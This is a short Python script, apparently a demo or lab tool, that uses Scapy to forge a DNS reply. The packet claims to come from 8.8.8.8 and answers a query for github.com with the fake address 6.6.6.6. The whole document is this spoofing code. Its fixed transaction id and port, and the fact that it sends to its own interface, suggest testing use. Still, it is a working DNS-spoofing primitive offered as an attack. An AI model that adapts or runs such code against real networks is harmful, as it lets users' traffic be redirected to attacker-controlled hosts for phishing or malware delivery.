from scapy.all import Ether, IP, UDP, DNS, DNSQR, DNSRR, sendp, get_if_hwaddr, get_if_addr

INTERFACE = "eth0"
DOMAIN = "github.com"
FAKE_IP = "6.6.6.6"

pkt = (
    Ether(dst=get_if_hwaddr(INTERFACE))
    / IP(src="8.8.8.8", dst=get_if_addr(INTERFACE))
    / UDP(sport=53, dport=54321)
    / DNS(id=0xBBBB, qr=1, aa=1, qd=DNSQR(qname=DOMAIN), an=DNSRR(rrname=DOMAIN, ttl=60, rdata=FAKE_IP))
)
sendp(pkt, iface=INTERFACE, verbose=False)
print("[+] Fake DNS packet sent!")
